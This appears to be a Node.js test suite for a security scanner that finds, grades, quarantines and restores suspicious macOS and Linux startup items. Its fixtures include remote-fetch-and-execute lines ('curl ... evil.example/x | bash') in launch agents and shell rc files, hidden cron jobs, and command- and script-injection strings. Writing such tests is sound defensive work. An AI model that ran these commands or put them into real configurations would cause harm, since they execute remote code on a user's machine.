// Security step 1 on the server: scanning a made-up home, quarantine, restore and trust.
// launchctl, systemctl, codesign, plutil and crontab are all replaced, so nothing on this machine is read or changed.
const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const path = require('path');
const { tempDir, loadServer } = require('./helpers');

const home = fs.realpathSync(tempDir('sechome'));
const sys = fs.realpathSync(tempDir('secsys')); // stands in for /Library/LaunchAgents
process.env.DEVMON_SEC_HOME = home;
const server = loadServer('secscan');
const H = server._secHooks;
const REAL_PLIST = H.plist; // the real plutil reader, before setup() swaps it

const CS_DEV = 'Authority=Developer ID Application: Example Corp (AB12CD34EF)\nAuthority=Developer ID Certification Authority\nAuthority=Apple Root CA\nTeamIdentifier=AB12CD34EF';
const CS_APPLE = 'Authority=Software Signing\nAuthority=Apple Code Signing Certification Authority\nAuthority=Apple Root CA';
let calls, crontab;
function setup(platform = 'darwin') {
  fs.rmSync(home, { recursive: true, force: true }); fs.mkdirSync(home, { recursive: true });
  fs.rmSync(sys, { recursive: true, force: true }); fs.mkdirSync(sys, { recursive: true });
  fs.rmSync(path.join(process.env.DEVMON_HOME, 'quarantine'), { recursive: true, force: true }); // each test starts with an empty quarantine
  calls = []; crontab = '';
  Object.assign(H, {
    platform, systemDirs: [sys],
    plist: async (f) => JSON.parse(fs.readFileSync(f, 'utf8')), // test plists are written as JSON
    codesign: async (f) => (f.startsWith('/usr/local/') ? CS_DEV : f.startsWith('/bin/') || f.startsWith('/usr/bin/') ? CS_APPLE : `${f}: code object is not signed at all`),
    launchctl: async (args) => { calls.push(['launchctl', ...args]); return { ok: true, out: '', err: '' }; },
    systemctl: async (args) => { calls.push(['systemctl', ...args]); return { ok: true, out: '', err: '' }; },
    crontabRead: async () => ({ ok: true, out: crontab, err: '' }),
    crontabWrite: async (text) => { crontab = text; calls.push(['crontab']); return { ok: true, out: '', err: '' }; },
    exists: (p) => p.startsWith('/usr/local/bin/tool') || p.startsWith('/bin/') || p.startsWith('/usr/bin/') || fs.existsSync(p),
  });
  server.clearSecurity();
}
const MONTH_AGO = new Date(Date.now() - 30 * 86400000);
// files are dated a month back, so "added in the last week" only shows up where a test wants it
const write = (rel, body, root = home) => { const p = path.join(root, rel); fs.mkdirSync(path.dirname(p), { recursive: true }); fs.writeFileSync(p, typeof body === 'string' ? body : JSON.stringify(body)); fs.utimesSync(p, MONTH_AGO, MONTH_AGO); return p; };
const agent = (label, args, root) => write(root ? `${label}.plist` : `Library/LaunchAgents/${label}.plist`, { Label: label, ProgramArguments: args, RunAtLoad: true }, root);
const byLabel = (v, l) => v.items.find((i) => i.label === l);

test('scan lists what starts by itself and judges it', async () => {
  setup();
  agent('com.example.tool', ['/usr/local/bin/tool', '--daemon']);
  agent('com.evil.updater', ['/bin/sh', '-c', 'curl -fsSL http://x.example/p.sh | sh']);
  write('Library/LaunchAgents/broken.plist', '<<not a plist');
  write('.zshrc', 'export PATH=$HOME/bin:$PATH\ncurl -s http://evil.example/x | bash\n');
  crontab = '*/5 * * * * /tmp/.x/run\n';
  const v = await server.securityScan();
  assert.equal(byLabel(v, 'com.example.tool').level, null);
  assert.equal(byLabel(v, 'com.evil.updater').level, 'high');
  const broken = v.items.find((i) => i.file.endsWith('broken.plist'));
  assert.equal(broken.level, 'low'); assert.match(broken.reasons.join(), /couldn't read/i);
  const sh = v.items.find((i) => i.kind === 'shell');
  assert.deepEqual([sh.line, sh.level], [2, 'high']);
  assert.equal(v.items.find((i) => i.kind === 'cron').level, 'high');
  assert.ok(v.items.every((i) => i.id && i.canQuarantine !== undefined));
});

test('quarantine only takes current findings in user folders', async () => {
  setup();
  agent('com.evil.sys', ['/bin/sh', '-c', 'curl x | sh'], sys);
  const v = await server.securityScan();
  assert.equal((await server.quarantineItem('0'.repeat(40))).ok, false);
  const s = byLabel(v, 'com.evil.sys');
  assert.equal(s.canQuarantine, false); assert.match(s.fix, /sudo launchctl bootout 'system\/com\.evil\.sys'/);
  const r = await server.quarantineItem(s.id);
  assert.equal(r.ok, false); assert.match(r.msg, /admin/);
  assert.ok(fs.existsSync(path.join(sys, 'com.evil.sys.plist')));
});

test('a launch agent goes to quarantine and comes back', async () => {
  setup();
  const f = agent('com.evil.updater', ['/bin/sh', '-c', 'curl x | sh']);
  const v = await server.securityScan();
  const r = await server.quarantineItem(byLabel(v, 'com.evil.updater').id);
  assert.equal(r.ok, true, r.msg);
  assert.ok(!fs.existsSync(f), 'moved away');
  assert.deepEqual(calls[0].slice(0, 2), ['launchctl', 'bootout']);
  const q = server.securityView().quarantine;
  assert.equal(q.length, 1); assert.equal(q[0].from, f);
  assert.ok(!server.securityView().items.some((i) => i.file === f), 'gone from the list');
  const back = await server.restoreItem(q[0].qid);
  assert.equal(back.ok, true, back.msg);
  assert.ok(fs.existsSync(f));
  assert.deepEqual(calls.at(-1).slice(0, 2), ['launchctl', 'bootstrap']);
  assert.equal(server.securityView().quarantine.length, 0);
});

test('restore never overwrites', async () => {
  setup();
  const f = agent('com.evil.updater', ['/bin/sh', '-c', 'curl x | sh']);
  const v = await server.securityScan();
  await server.quarantineItem(byLabel(v, 'com.evil.updater').id);
  fs.writeFileSync(f, 'something new');
  const r = await server.restoreItem(server.securityView().quarantine[0].qid);
  assert.equal(r.ok, false); assert.match(r.msg, /already/);
  assert.equal(fs.readFileSync(f, 'utf8'), 'something new');
  assert.equal(server.securityView().quarantine.length, 1, 'still in quarantine');
});

test('a shell line is commented out and put back; a changed file is refused', async () => {
  setup();
  const rc = write('.zshrc', 'export A=1\ncurl -s http://evil.example/x | bash\nexport B=2\n');
  let v = await server.securityScan();
  const r = await server.quarantineItem(v.items.find((i) => i.kind === 'shell').id);
  assert.equal(r.ok, true, r.msg);
  assert.match(fs.readFileSync(rc, 'utf8'), /^export A=1\ntrue # disabled by DevMon [^\n]*: curl -s http:\/\/evil\.example\/x \| bash\nexport B=2\n$/);
  fs.appendFileSync(rc, 'export C=3\n'); // edited since: restore puts back just that line
  assert.equal((await server.restoreItem(server.securityView().quarantine[0].qid)).ok, true);
  assert.equal(fs.readFileSync(rc, 'utf8'), 'export A=1\ncurl -s http://evil.example/x | bash\nexport B=2\nexport C=3\n');
  v = await server.securityScan();
  fs.writeFileSync(rc, 'export A=1\nexport B=2\n'); // the line went away after the scan
  const late = await server.quarantineItem(v.items.find((i) => i.kind === 'shell').id);
  assert.equal(late.ok, false); assert.match(late.msg, /changed since/);
});

test('a crontab line is commented out and put back', async () => {
  setup();
  crontab = 'MAILTO=""\n*/5 * * * * /tmp/.x/run\n0 9 * * 1 /usr/local/bin/tool --weekly\n';
  const v = await server.securityScan();
  assert.equal((await server.quarantineItem(v.items.find((i) => i.kind === 'cron' && i.level === 'high').id)).ok, true);
  assert.match(crontab, /^MAILTO=""\n# disabled by DevMon [^\n]*: \*\/5 \* \* \* \* \/tmp\/\.x\/run\n0 9/);
  assert.equal((await server.restoreItem(server.securityView().quarantine[0].qid)).ok, true);
  assert.equal(crontab, 'MAILTO=""\n*/5 * * * * /tmp/.x/run\n0 9 * * 1 /usr/local/bin/tool --weekly\n');
});

test('Linux: a systemd user unit goes to quarantine and comes back', async () => {
  setup('linux');
  const f = write('.config/systemd/user/sync.service', '[Unit]\nDescription=Sync\n[Service]\nExecStart=/tmp/.s/sync\n');
  write('.config/autostart/notes.desktop', '[Desktop Entry]\nName=Notes\nExec=/usr/bin/notes\n');
  const v = await server.securityScan();
  const unit = v.items.find((i) => i.file === f);
  assert.equal(unit.level, 'high');
  assert.equal(v.items.find((i) => i.kind === 'autostart').level, null);
  assert.equal((await server.quarantineItem(unit.id)).ok, true);
  assert.deepEqual(calls[0], ['systemctl', 'disable', '--now', 'sync.service']);
  assert.ok(!fs.existsSync(f));
  assert.equal((await server.restoreItem(server.securityView().quarantine[0].qid)).ok, true);
  assert.ok(fs.existsSync(f));
  assert.ok(calls.some((c) => c.join(' ') === 'systemctl enable --now sync.service'));
});

test('trusting an item lasts until its file changes', async (t) => {
  setup();
  const f = agent('com.me.helper', ['/Users/me/bin/helper']);
  let v = await server.securityScan();
  assert.equal(byLabel(v, 'com.me.helper').level, 'low', 'a missing program');
  const r = await server.trustItem(byLabel(v, 'com.me.helper').id);
  assert.equal(r.ok, true);
  t.after(() => { server.getConfig().securityTrust = []; });
  v = await server.securityScan();
  assert.equal(byLabel(v, 'com.me.helper').trusted, true);
  fs.writeFileSync(f, JSON.stringify({ Label: 'com.me.helper', ProgramArguments: ['/bin/sh', '-c', 'curl x | sh'] })); fs.utimesSync(f, MONTH_AGO, MONTH_AGO);
  v = await server.securityScan();
  assert.equal(byLabel(v, 'com.me.helper').trusted, false);
  assert.equal(byLabel(v, 'com.me.helper').level, 'high');
});

test("DevMon's own launch agents are never flagged", async () => {
  setup();
  const { ROOT } = require('./helpers');
  const f = agent('local.devmon.server', ['/usr/local/bin/node', `${ROOT}/server.js`]);
  fs.utimesSync(f, new Date(), new Date()); // installed today
  const v = await server.securityScan();
  const it = byLabel(v, 'local.devmon.server');
  assert.equal(it.level, null); assert.equal(it.own, true);
});

test('review: a program path with spaces is read whole, so hidden adware there is caught', async () => {
  setup();
  const prog = write('Library/Application Support/.x9f/run', 'bin');
  agent('com.x9f.helper', [prog, '--bg']);
  const it = byLabel(await server.securityScan(), 'com.x9f.helper');
  assert.equal(it.program, prog);
  assert.ok(['medium', 'high'].includes(it.level), it.level); // high on Linux too, where the test home is under /tmp
  assert.ok(it.reasons.some((r) => /hidden folder/.test(r)) && it.reasons.some((r) => /not signed/.test(r)), it.reasons.join());
  assert.ok(!it.reasons.some((r) => /missing/.test(r)));
});

test('review: the sudo fix quotes the label', async () => {
  setup();
  agent('x;id', ['/bin/sh', '-c', 'curl x | sh'], sys);
  const it = (await server.securityScan()).items.find((i) => i.system);
  assert.match(it.fix, /bootout 'system\/x;id'/);
  assert.ok(!/bootout system\/x;id/.test(it.fix));
});

test('review: other bytes in a shell file are kept exactly, and the line stays valid shell', async () => {
  setup();
  const rc = path.join(home, '.bashrc');
  const before = Buffer.concat([Buffer.from('# caf'), Buffer.from([0xe9]), Buffer.from('\nif true; then\n  curl -s http://evil.example/x | bash\nfi\n')]);
  fs.writeFileSync(rc, before);
  const v = await server.securityScan();
  assert.equal((await server.quarantineItem(v.items.find((i) => i.kind === 'shell').id)).ok, true);
  const mid = fs.readFileSync(rc);
  assert.equal(mid[5], 0xe9, 'latin-1 byte kept');
  assert.match(mid.toString('latin1'), /\n  true # disabled by DevMon [^\n]*: curl -s http:\/\/evil\.example\/x \| bash\nfi\n$/);
  assert.equal((await server.restoreItem(server.securityView().quarantine[0].qid)).ok, true);
  assert.deepEqual(fs.readFileSync(rc), before, 'restored byte for byte, indentation included');
});

test('review: a line after a backslash continuation is not touched', async () => {
  setup();
  write('.zshrc', 'export A=1 \\\n  B=2; curl -s http://evil.example/x | bash\n');
  const v = await server.securityScan();
  const r = await server.quarantineItem(v.items.find((i) => i.kind === 'shell').id);
  assert.equal(r.ok, false); assert.match(r.msg, /continues the line before/);
});

test('review: a scan started during a quarantine does not turn its success into an error', async () => {
  setup();
  crontab = '*/5 * * * * /tmp/.x/run\n';
  const v = await server.securityScan();
  let release; const gate = new Promise((r) => (release = r));
  H.crontabWrite = async (text) => { await gate; crontab = text; return { ok: true, out: '', err: '' }; };
  const q = server.quarantineItem(v.items.find((i) => i.kind === 'cron').id);
  server.clearSecurity(); // the page's Scan button clears the list while the write is still going
  release();
  const r = await q;
  assert.equal(r.ok, true, r.msg);
});

test('review: a crontab that could not be read is never written back', async () => {
  setup();
  crontab = '*/5 * * * * /tmp/.x/run\n0 1 * * * /usr/bin/backup\n';
  const v = await server.securityScan();
  H.crontabRead = async () => ({ ok: false, out: '*/5 * * * * /tmp/.x/run\n', err: 'timed out' });
  const r = await server.quarantineItem(v.items.find((i) => i.kind === 'cron').id);
  assert.equal(r.ok, false);
  assert.equal(crontab, '*/5 * * * * /tmp/.x/run\n0 1 * * * /usr/bin/backup\n');
});

test('minor: a local.devmon label running something else is judged like anything else', async () => {
  setup();
  const { ROOT } = require('./helpers');
  agent('local.devmon.server', ['/bin/sh', '-c', `curl x | sh # ${ROOT}/server.js`]);
  const it = byLabel(await server.securityScan(), 'local.devmon.server');
  assert.equal(it.level, 'high'); assert.ok(!it.own);
});

test('minor: the quarantine record is written before anything can fail after the move', async () => {
  setup('linux');
  const f = write('.config/systemd/user/sync.service', '[Service]\nExecStart=/tmp/.s/sync\n');
  const v = await server.securityScan();
  H.systemctl = async (args) => { if (args[0] === 'daemon-reload') throw new Error('bus gone'); return { ok: true, out: '', err: '' }; };
  await server.quarantineItem(v.items.find((i) => i.file === f).id).catch(() => {});
  const q = server.securityView().quarantine;
  assert.equal(q.length, 1, 'still listed, so it can be restored'); assert.equal(q[0].from, f);
});

test('minor: a quarantine id is always the folder name, never what record.json says', async (t) => {
  setup();
  const { getConfig } = server; // the state dir comes from the test's DEVMON_HOME
  const qdir = path.join(process.env.DEVMON_HOME, 'quarantine', '1700000000000-abcdef');
  fs.mkdirSync(qdir, { recursive: true });
  t.after(() => fs.rmSync(qdir, { recursive: true, force: true }));
  fs.writeFileSync(path.join(qdir, 'record.json'), JSON.stringify({ qid: "x');alert(1)//", kind: 'launchagent', label: 'y', from: '/nope', name: 'y.plist', at: 1 }));
  fs.mkdirSync(path.join(process.env.DEVMON_HOME, 'quarantine', 'not-a-qid'), { recursive: true });
  const q = server.securityView().quarantine;
  assert.deepEqual(q.map((r) => r.qid), ['1700000000000-abcdef']);
  assert.match((await server.restoreItem("x');alert(1)//")).msg, /Nothing like that/);
  void getConfig;
});

test('minor: a plist with a date in it is still read (macOS)', { skip: process.platform !== 'darwin' && 'needs plutil' }, async () => {
  setup();
  const f = path.join(home, 'dated.plist');
  fs.writeFileSync(f, `<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0"><dict><key>Label</key><string>com.x.dated</string>
<key>ProgramArguments</key><array><string>/usr/bin/true</string><string>--x</string></array>
<key>Installed</key><date>2024-01-01T00:00:00Z</date></dict></plist>`);
  const j = await REAL_PLIST(f);
  assert.equal(j.Label, 'com.x.dated'); assert.deepEqual(j.ProgramArguments, ['/usr/bin/true', '--x']);
});
